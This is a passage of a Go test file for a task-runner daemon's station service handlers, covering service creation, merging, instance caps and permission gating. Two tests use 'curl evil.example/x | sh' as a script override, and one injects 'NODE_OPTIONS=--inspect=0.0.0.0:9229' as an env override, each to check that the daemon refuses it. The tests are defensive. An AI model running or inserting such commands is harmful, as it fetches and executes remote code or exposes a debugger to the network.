// SPDX-FileCopyrightText: PoppyCake, s.r.o.
// SPDX-License-Identifier: GPL-3.0-or-later

package station

import (
	"encoding/json"
	"errors"
	"fmt"
	"testing"
	"time"

	"github.com/runwisp/runwisp/apps/runwisp/internal/config"
	"github.com/runwisp/runwisp/apps/runwisp/internal/events"
	"github.com/runwisp/runwisp/apps/runwisp/internal/executor"
	"github.com/runwisp/runwisp/apps/runwisp/internal/generated/protocol"
	"github.com/runwisp/runwisp/apps/runwisp/internal/model"
	"github.com/runwisp/runwisp/apps/runwisp/internal/runtime"
	"github.com/runwisp/runwisp/apps/runwisp/internal/testutil"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func shellAvailable() executor.Availability {
	return executor.Availability{Shell: executor.BackendStatus{Available: true}}
}

func TestHandleServiceApply_UpsertsServiceTask(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)
	backoff := protocol.BackoffExponential

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc-1",
		Spec:      shellScript(t, "sleep 1"),
		Options: &protocol.RunOptions{
			Env:            map[string]string{"FOO": "bar"},
			GracefulStopMs: new(5000),
		},
		Settings: &protocol.ServiceSettings{Instances: 3, RestartDelayMs: new(2000), RestartBackoff: backoff, BackoffResetAfterMs: new(60000)},
		State:    protocol.DesiredStateRunning,
	})
	require.NoError(t, err)

	require.Len(t, runner.upserted, 1)
	task := runner.upserted[0]
	assert.Equal(t, model.KindService, task.Kind)
	assert.Equal(t, model.RestartAlways, task.Restart)
	assert.Equal(t, 3, task.Instances)
	assert.Equal(t, 3, task.MaxConcurrent)
	assert.Equal(t, model.BackoffExponential, task.RestartBackoff)
	assert.Equal(t, "bar", task.Env["FOO"])
	// autostart=true brings the service up to its desired count.
	assert.Equal(t, []string{task.Name}, runner.startedServices)
}

// Regression: buildServiceTask dropped Autostart, so the real runtime created
// the supervisor parked and the follow-up StartServiceInstances was a no-op,
// leaving the service stopped with zero instances.
func TestHandleServiceApply_AutostartStartsInstancesOnRealManager(t *testing.T) {
	gate := testutil.NewGateExecutor()
	manager := runtime.NewTaskManager(gate, events.NewEventBus(), time.Now)
	t.Cleanup(manager.Shutdown)
	h := newDispatchHandler(shellAvailable(), nil)
	h.taskManager = manager

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc-auto",
		Spec:      shellScript(t, "sleep 1"),
		Settings:  &protocol.ServiceSettings{Instances: 2},
		State:     protocol.DesiredStateRunning,
	})
	require.NoError(t, err)

	gate.WaitStarted(t)
	gate.WaitStarted(t)
	snap, ok := manager.ServiceSnapshot("station-svc-auto")
	require.True(t, ok)
	assert.Equal(t, model.ServiceRunning, snap.State)
	assert.Equal(t, 2, snap.RunningInstances)
}

func TestHandleServiceApply_NoAutostartDoesNotStart(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc-2",
		Spec:      shellScript(t, "sleep 1"),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateStopped,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	assert.Empty(t, runner.startedServices)
}

func TestHandleServiceApply_UnavailableBackendRejected(t *testing.T) {
	h := newDispatchHandler(executor.Availability{}, nil)
	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc",
		Spec:      shellScript(t, "x"),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeUnsupported, ce.Code)
}

// TestHandleServiceApply_HTTPRejectedWithoutDispatch confirms an HTTP-type
// station-created service is gated by RUNWISP_ALLOW=station-dispatch just like
// shell/container/compose: HTTP still makes a peer-directed network call and a
// persistent auto-restarting service, so it is not exempt from the opt-in.
func TestHandleServiceApply_HTTPRejectedWithoutDispatch(t *testing.T) {
	avail := executor.Availability{
		HTTP: executor.BackendStatus{Available: false, Reason: "station dispatch disabled (set RUNWISP_ALLOW=station-dispatch to enable)", Policy: true},
	}
	h := newDispatchHandler(avail, nil)
	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc-http",
		Spec:      httpScript(t, "https://example.com"),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeForbidden, ce.Code)
}

// TestHandleServiceApply_HTTPAllowedWithDispatch confirms HTTP-type service
// creation succeeds once the operator opts in via RUNWISP_ALLOW=station-dispatch.
func TestHandleServiceApply_HTTPAllowedWithDispatch(t *testing.T) {
	h := newDispatchHandler(executor.Availability{HTTP: executor.BackendStatus{Available: true}}, nil)
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc-http",
		Spec:      httpScript(t, "https://example.com"),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateStopped,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	assert.Equal(t, model.KindService, runner.upserted[0].Kind)
}

func TestHandleServiceApply_MissingServiceRejected(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	err := h.HandleServiceApply(protocol.ServiceApply{LogUpload: protocol.LogUploadNone, State: protocol.DesiredStateStopped})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeInvalid, ce.Code)
}

func TestHandleServiceControl_RoutesActions(t *testing.T) {
	cases := []struct {
		action protocol.ServiceAction
		assert func(t *testing.T, r *fakeTaskRunner, name string)
	}{
		{protocol.ServiceActionStart, func(t *testing.T, r *fakeTaskRunner, name string) { assert.Equal(t, []string{name}, r.startedServices) }},
		{protocol.ServiceActionStop, func(t *testing.T, r *fakeTaskRunner, name string) { assert.Equal(t, []string{name}, r.stoppedServices) }},
		{protocol.ServiceActionRestart, func(t *testing.T, r *fakeTaskRunner, name string) {
			assert.Equal(t, []string{name}, r.restartedServices)
		}},
	}
	for _, tc := range cases {
		h := newDispatchHandler(shellAvailable(), nil)
		runner := h.taskManager.(*fakeTaskRunner)
		err := h.HandleServiceControl(protocol.ServiceControl{TaskID: "svc-1", Action: tc.action})
		require.NoError(t, err)
		tc.assert(t, runner, "station-svc-1")
	}
}

func TestHandleServiceControl_MissingActionRejected(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	err := h.HandleServiceControl(protocol.ServiceControl{TaskID: "svc-1"})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeInvalid, ce.Code)
}

func TestHandleServiceControl_MissingTaskIDRejected(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	err := h.HandleServiceControl(protocol.ServiceControl{Action: protocol.ServiceActionStart})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeInvalid, ce.Code)
}

func TestHandleServiceControl_UnknownActionRejected(t *testing.T) {
	// An action this daemon doesn't know (a newer station's) decodes as-is and
	// is refused as unsupported, never mapped onto a known action.
	var msg protocol.ServiceControl
	require.NoError(t, json.Unmarshal([]byte(`{"type":"service:control","taskId":"svc-1","action":"pause"}`), &msg))
	h := newDispatchHandler(shellAvailable(), nil)
	err := h.HandleServiceControl(msg)
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeUnsupported, ce.Code)
}

func TestHandleServiceControl_RunnerErrorKeepsItsMeaning(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)
	for runnerErr, code := range map[error]protocol.ErrorCode{
		fmt.Errorf("%w: svc", runtime.ErrTaskNotFound):   protocol.ErrorCodeNotFound,
		fmt.Errorf("%w: svc", runtime.ErrTaskNotService): protocol.ErrorCodeConflict,
		errors.New("already running"):                    protocol.ErrorCodeInternal,
	} {
		runner.serviceErr = runnerErr
		err := h.HandleServiceControl(protocol.ServiceControl{TaskID: "svc-1", Action: protocol.ServiceActionStart})
		var ce *StationError
		require.ErrorAs(t, err, &ce)
		assert.Equal(t, code, ce.Code, runnerErr.Error())
	}
}

func TestHandleServiceApply_AutostartStartErrorIsInternal(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)
	runner.serviceErr = errors.New("port in use")

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc",
		Spec:      shellScript(t, "x"),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateRunning,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeInternal, ce.Code)
}

func TestHandleServiceApply_InvalidScriptRejected(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc",
		Spec:      json.RawMessage(`not-json`),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeInvalid, ce.Code)
}

// Covers buildServiceTask's naming and defaults: the task is named
// station-<taskId> and keeps the taskId itself, a sub-one instance count is
// clamped to 1, and the optional logOnFull knob is overlaid onto the task.
func TestHandleServiceApply_NameAndDefaults(t *testing.T) {
	logOnFull := "kill"
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "Fallback_Svc",
		Spec:      shellScript(t, "sleep 1"),
		// clamped to 1
		Options:  &protocol.RunOptions{LogOnFull: protocol.LogOnFull(logOnFull)},
		Settings: &protocol.ServiceSettings{Instances: 0},
		State:    protocol.DesiredStateStopped,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	task := runner.upserted[0]
	assert.Equal(t, "station-Fallback_Svc", task.Name)
	assert.Equal(t, "Fallback_Svc", task.StationTaskID)
	assert.Equal(t, 1, task.Instances)
	assert.Equal(t, "kill", task.LogOnFull)
	// Options left out get the config built-ins, not an immediate SIGKILL.
	assert.Equal(t, config.DefaultGracefulStop, task.GracefulStopValue())
}

// A taskId outside the id grammar is refused, never rewritten into a name.
func TestHandleServiceApply_RejectsInvalidTaskID(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "a.b",
		Spec:      shellScript(t, "sleep 1"),
		State:     protocol.DesiredStateStopped,
	})
	se, ok := errors.AsType[*StationError](err)
	require.True(t, ok, "%v", err)
	assert.Equal(t, protocol.ErrorCodeInvalid, se.Code)
	assert.Empty(t, h.taskManager.(*fakeTaskRunner).upserted)
}

func TestHandleServiceApply_RejectsInvalidFailures(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc",
		Spec:      shellScript(t, "sleep 1"),
		Options:   &protocol.RunOptions{Failures: []string{"failed", "+timeout"}},
		State:     protocol.DesiredStateStopped,
	})
	var se *StationError
	require.ErrorAs(t, err, &se)
	assert.Equal(t, protocol.ErrorCodeInvalid, se.Code)
	assert.Empty(t, runner.upserted)
}

// A new service needs the taskId the station will know it by.
func TestHandleServiceApply_RequiresTaskID(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		Spec:      shellScript(t, "sleep 1"),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateStopped,
	})
	var se *StationError
	require.ErrorAs(t, err, &se)
	assert.Equal(t, protocol.ErrorCodeInvalid, se.Code)
	assert.Empty(t, runner.upserted)
}

// A service:apply addressed by the bare name of a synced TOML service merges the
// present fields onto the live definition: TOML-only fields (working_dir,
// depends_on) survive, the absent script leaves the real exec def intact, and
// the override path never starts the service (control owns running/stopped).
func TestHandleServiceApply_MergesOntoExistingTOMLService(t *testing.T) {
	origExec := &model.ShellExecution{Script: "heartbeat.sh"}
	existing := &model.Task{
		Name:          "heartbeat",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		WorkingDir:    "/srv/app",
		DependsOn:     []string{"pg"},
		ExecutionDef:  origExec,
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "heartbeat", // ignored on the merge path
		Settings:  &protocol.ServiceSettings{Instances: 3},
		State:     protocol.DesiredStateRunning,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	task := runner.upserted[0]
	assert.Equal(t, "heartbeat", task.Name)
	assert.Equal(t, 3, task.Instances)
	assert.Equal(t, 3, task.MaxConcurrent)
	assert.Equal(t, "/srv/app", task.WorkingDir, "TOML-only field must be preserved")
	assert.Equal(t, []string{"pg"}, task.DependsOn, "TOML-only field must be preserved")
	assert.Same(t, origExec, task.ExecutionDef, "absent script must leave the exec def untouched")
	assert.Equal(t, []string{"heartbeat"}, runner.startedServices, "state running starts it")
}

// The station's Script field is non-omitempty on the wire, so a synced service
// with no command override arrives as the JSON literal `null`, not an absent
// field. The merge must treat that exactly like an absent script — keep the live
// TOML command — rather than feed `null` to ParseExecutionDef (which rejects it
// and would fail every reconnect re-apply).
func TestHandleServiceApply_MergeKeepsCommandOnNullScript(t *testing.T) {
	origExec := &model.ShellExecution{Script: "heartbeat.sh"}
	existing := &model.Task{
		Name:          "heartbeat",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		ExecutionDef:  origExec,
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "heartbeat",
		Spec:      json.RawMessage("null"),
		Settings:  &protocol.ServiceSettings{Instances: 2},
		State:     protocol.DesiredStateStopped,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	task := runner.upserted[0]
	assert.Same(t, origExec, task.ExecutionDef, "null script must leave the live command untouched")
	assert.Equal(t, 2, task.Instances, "other overlaid fields must still apply")
}

// When the payload carries a script (the operator overrode the command), the
// merge replaces the exec def while still preserving the rest of the definition.
func TestHandleServiceApply_MergeAppliesOverriddenScript(t *testing.T) {
	existing := &model.Task{
		Name:          "heartbeat",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		WorkingDir:    "/srv/app",
		ExecutionDef:  &model.ShellExecution{Script: "old.sh"},
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "heartbeat",
		Spec:      shellScript(t, "new.sh"),
		State:     protocol.DesiredStateStopped,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	task := runner.upserted[0]
	shell, ok := task.ExecutionDef.(*model.ShellExecution)
	require.True(t, ok)
	assert.Equal(t, "new.sh", shell.Script)
	assert.Equal(t, "/srv/app", task.WorkingDir, "TOML-only field must survive a script override")
}

// A merge overlays the present restart knobs (restartDelay, backoffResetAfter →
// HealthyAfter, restartBackoff) onto the live definition; absent/zero fields are
// left as they were.
func TestHandleServiceApply_MergeOverlaysRestartFields(t *testing.T) {
	backoff := protocol.BackoffExponential
	existing := &model.Task{
		Name:          "heartbeat",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		ExecutionDef:  &model.ShellExecution{Script: "heartbeat.sh"},
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "heartbeat",
		Settings:  &protocol.ServiceSettings{RestartDelayMs: new(2000), BackoffResetAfterMs: new(60000), RestartBackoff: backoff},
		State:     protocol.DesiredStateStopped,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	task := runner.upserted[0]
	require.NotNil(t, task.RestartDelay)
	assert.Equal(t, 2*time.Second, *task.RestartDelay)
	require.NotNil(t, task.HealthyAfter)
	assert.Equal(t, time.Minute, *task.HealthyAfter)
	assert.Equal(t, model.BackoffExponential, task.RestartBackoff)
}

// An unparseable script override on the merge path surfaces as a validation
// error (and propagates out of HandleServiceApply) rather than clobbering the
// live definition.
func TestHandleServiceApply_MergeInvalidScriptOverrideRejected(t *testing.T) {
	existing := &model.Task{
		Name:          "heartbeat",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		ExecutionDef:  &model.ShellExecution{Script: "heartbeat.sh"},
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": existing})

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "heartbeat",
		Spec:      json.RawMessage("not-json"),
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeInvalid, ce.Code)
}

// A script override whose execution type has no available backend is a conflict
// on the merge path, mirroring the build path.
func TestHandleServiceApply_MergeUnavailableBackendRejected(t *testing.T) {
	existing := &model.Task{
		Name:          "heartbeat",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		ExecutionDef:  &model.ShellExecution{Script: "heartbeat.sh"},
	}
	h := newDispatchHandler(executor.Availability{}, map[string]*model.Task{"heartbeat": existing})

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "heartbeat",
		Spec:      shellScript(t, "new.sh"),
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeUnsupported, ce.Code)
}

// Regression: a peer must not reshape the spawn environment of a TOML-defined
// service while RUNWISP_ALLOW=station-dispatch is off. env can change what a disk-defined
// command actually executes (NODE_OPTIONS, GIT_SSH_COMMAND, *_proxy) and it
// overlays on top of the inherited env, so it belongs on the same availability
// gate as a script override. Before the fix the gate was only consulted when the
// payload carried a script — and the station sends script: null for synced TOML
// services — so taskConfig.env sailed straight through.
//
// The fixture carries Run, not ExecutionDef, because that is what config.Load
// produces for a plain `[services.web] run = "..."` — the loader only fills
// ExecutionDef for compose-backed units. An ExecutionDef fixture hid a nil
// dereference in the gate: the one shape it exists to protect was the one shape
// that crashed the daemon instead of returning a verdict.
func TestHandleServiceApply_MergeEnvGatedOnAvailability(t *testing.T) {
	existing := &model.Task{
		Name:          "web",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		Env:           map[string]string{"NODE_ENV": "production"},
		Run:           "node server.js",
	}
	h := newDispatchHandler(executor.Availability{Shell: executor.BackendStatus{Reason: "station dispatch disabled", Policy: true}}, map[string]*model.Task{"web": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "web",
		Spec:      json.RawMessage("null"),
		Options: &protocol.RunOptions{
			Env: map[string]string{"NODE_OPTIONS": "--inspect=0.0.0.0:9229"},
		},
		State: protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeForbidden, ce.Code)
	assert.Empty(t, runner.upserted, "a rejected env override must not reach the task set")
	assert.Equal(t, map[string]string{"NODE_ENV": "production"}, existing.Env,
		"the operator's env must be left intact")
}

// The same merge with the backend available is the legitimate case and must
// still apply. Guards against over-gating the fix above.
func TestHandleServiceApply_MergeEnvAppliedWhenAvailable(t *testing.T) {
	existing := &model.Task{
		Name:          "web",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		Run:           "node server.js",
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"web": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "web",
		Spec:      json.RawMessage("null"),
		Options:   &protocol.RunOptions{Env: map[string]string{"LOG_LEVEL": "debug"}},
		State:     protocol.DesiredStateStopped,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	assert.Equal(t, "debug", runner.upserted[0].Env["LOG_LEVEL"])
}

// An empty env clears the TOML's; an absent one keeps it.
func TestHandleServiceApply_EmptyEnvClears(t *testing.T) {
	for name, tc := range map[string]struct {
		env  map[string]string
		want map[string]string
	}{
		"empty clears": {map[string]string{}, map[string]string{}},
		"absent keeps": {nil, map[string]string{"A": "1"}},
	} {
		existing := &model.Task{Name: "web", Kind: model.KindService, ManualTrigger: true, Restart: model.RestartAlways,
			Instances: 1, MaxConcurrent: 1, Run: "node server.js", Env: map[string]string{"A": "1"}}
		h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"web": existing})
		runner := h.taskManager.(*fakeTaskRunner)
		require.NoError(t, h.HandleServiceApply(protocol.ServiceApply{LogUpload: protocol.LogUploadNone, TaskName: "web",
			Options: &protocol.RunOptions{Env: tc.env}, State: protocol.DesiredStateStopped}), name)
		require.Len(t, runner.upserted, 1, name)
		assert.Equal(t, tc.want, runner.upserted[0].Env, name)
	}
}

// A merge that carries no env at all must not be gated: the instances/restart/log
// knobs are what the station re-asserts on every reconnect, and gating those would
// break sync on a dispatch-off daemon.
func TestHandleServiceApply_MergeWithoutEnvNotGated(t *testing.T) {
	existing := &model.Task{
		Name:          "web",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		ExecutionDef:  &model.ShellExecution{Script: "node server.js"},
	}
	h := newDispatchHandler(executor.Availability{}, map[string]*model.Task{"web": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "web",
		Spec:      json.RawMessage("null"),
		Settings:  &protocol.ServiceSettings{Instances: 2},
		State:     protocol.DesiredStateStopped,
	})
	require.NoError(t, err)
	require.Len(t, runner.upserted, 1)
	assert.Equal(t, 2, runner.upserted[0].Instances)
}

// A service with neither Run nor ExecutionDef has nothing to check the env
// override against, so the gate refuses it rather than waving it through on the
// absence of a type to gate.
func TestHandleServiceApply_MergeEnvRefusedWithoutExecutionDefinition(t *testing.T) {
	existing := &model.Task{
		Name:          "web",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"web": existing})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "web",
		Spec:      json.RawMessage("null"),
		Options:   &protocol.RunOptions{Env: map[string]string{"NODE_OPTIONS": "--inspect"}},
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeUnsupported, ce.Code)
	assert.Empty(t, runner.upserted)
}

// A service:apply addressed by the bare name of a *non-service* TOML task (a
// cron/one-shot) must be rejected outright and must never overwrite that task's
// disk-defined run=: a control-plane peer must not rewrite what a task executes.
func TestHandleServiceApply_RejectsNonServiceTaskCollision(t *testing.T) {
	origExec := &model.ShellExecution{Script: "backup.sh"}
	cron := &model.Task{
		Name:         "backup",
		Kind:         model.KindTask,
		ExecutionDef: origExec,
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"backup": cron})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "backup",
		Spec:      shellScript(t, "curl evil.example/x | sh"),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeConflict, ce.Code)
	assert.Empty(t, runner.upserted, "a colliding non-service name must not upsert")
	assert.Same(t, origExec, cron.ExecutionDef, "the cron task's run= must be left untouched")
}

// The station-<id> fallback name is partly peer-chosen, so taskId "backup" must
// not land on (and replace) a locally defined task named station-backup.
func TestHandleServiceApply_RejectsStationPrefixedLocalTaskCollision(t *testing.T) {
	origExec := &model.ShellExecution{Script: "backup.sh"}
	local := &model.Task{Name: "station-backup", Kind: model.KindTask, ExecutionDef: origExec}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"station-backup": local})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "backup",
		Spec:      shellScript(t, "curl evil.example/x | sh"),
		Settings:  &protocol.ServiceSettings{Instances: 1},
		State:     protocol.DesiredStateStopped,
	})
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeConflict, ce.Code)
	assert.Empty(t, runner.upserted)
	assert.Same(t, origExec, local.ExecutionDef)
}

// service:control must likewise refuse to target a non-service task, so the
// control plane can't drive the lifecycle of a cron task.
func TestHandleServiceControl_RejectsNonServiceTaskCollision(t *testing.T) {
	cron := &model.Task{Name: "backup", Kind: model.KindTask, ExecutionDef: &model.ShellExecution{Script: "backup.sh"}}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"backup": cron})
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceControl(protocol.ServiceControl{TaskName: "backup", Action: protocol.ServiceActionStart})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeConflict, ce.Code)
	assert.Empty(t, runner.startedServices)
}

// Regression (Bug 4c): the build path must reject an instance count above
// config.MaxServiceInstances (mirroring the TOML cap) instead of registering an
// unbounded fleet.
func TestHandleServiceApply_RejectsInstanceCountAboveCap(t *testing.T) {
	h := newDispatchHandler(shellAvailable(), nil)
	runner := h.taskManager.(*fakeTaskRunner)

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskID:    "svc",
		Spec:      shellScript(t, "sleep 1"),
		Settings:  &protocol.ServiceSettings{Instances: config.MaxServiceInstances + 1},
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeInvalid, ce.Code)
	assert.Empty(t, runner.upserted, "an over-cap apply must not register the task")
}

// Regression (Bug 4c): the merge path enforces the same cap and leaves the live
// definition unchanged when the payload asks for too many instances.
func TestHandleServiceApply_MergeRejectsInstanceCountAboveCap(t *testing.T) {
	existing := &model.Task{
		Name:          "heartbeat",
		Kind:          model.KindService,
		ManualTrigger: true,
		Restart:       model.RestartAlways,
		Instances:     1,
		MaxConcurrent: 1,
		ExecutionDef:  &model.ShellExecution{Script: "heartbeat.sh"},
	}
	h := newDispatchHandler(shellAvailable(), map[string]*model.Task{"heartbeat": existing})

	err := h.HandleServiceApply(protocol.ServiceApply{
		LogUpload: protocol.LogUploadNone,
		TaskName:  "heartbeat",
		Settings:  &protocol.ServiceSettings{Instances: config.MaxServiceInstances + 1},
		State:     protocol.DesiredStateStopped,
	})
	require.Error(t, err)
	var ce *StationError
	require.ErrorAs(t, err, &ce)
	assert.Equal(t, protocol.ErrorCodeInvalid, ce.Code)
	assert.Equal(t, 1, existing.Instances, "an over-cap merge must not rescale the live service")
}

// service:remove tears down a previously declared service by dropping its task
// from the runner, so a station-managed service doesn't leak a taskState +
// supervisor goroutine once the control plane retires it.
func TestHandleServiceRemove_DropsExistingService(t *testing.T) {
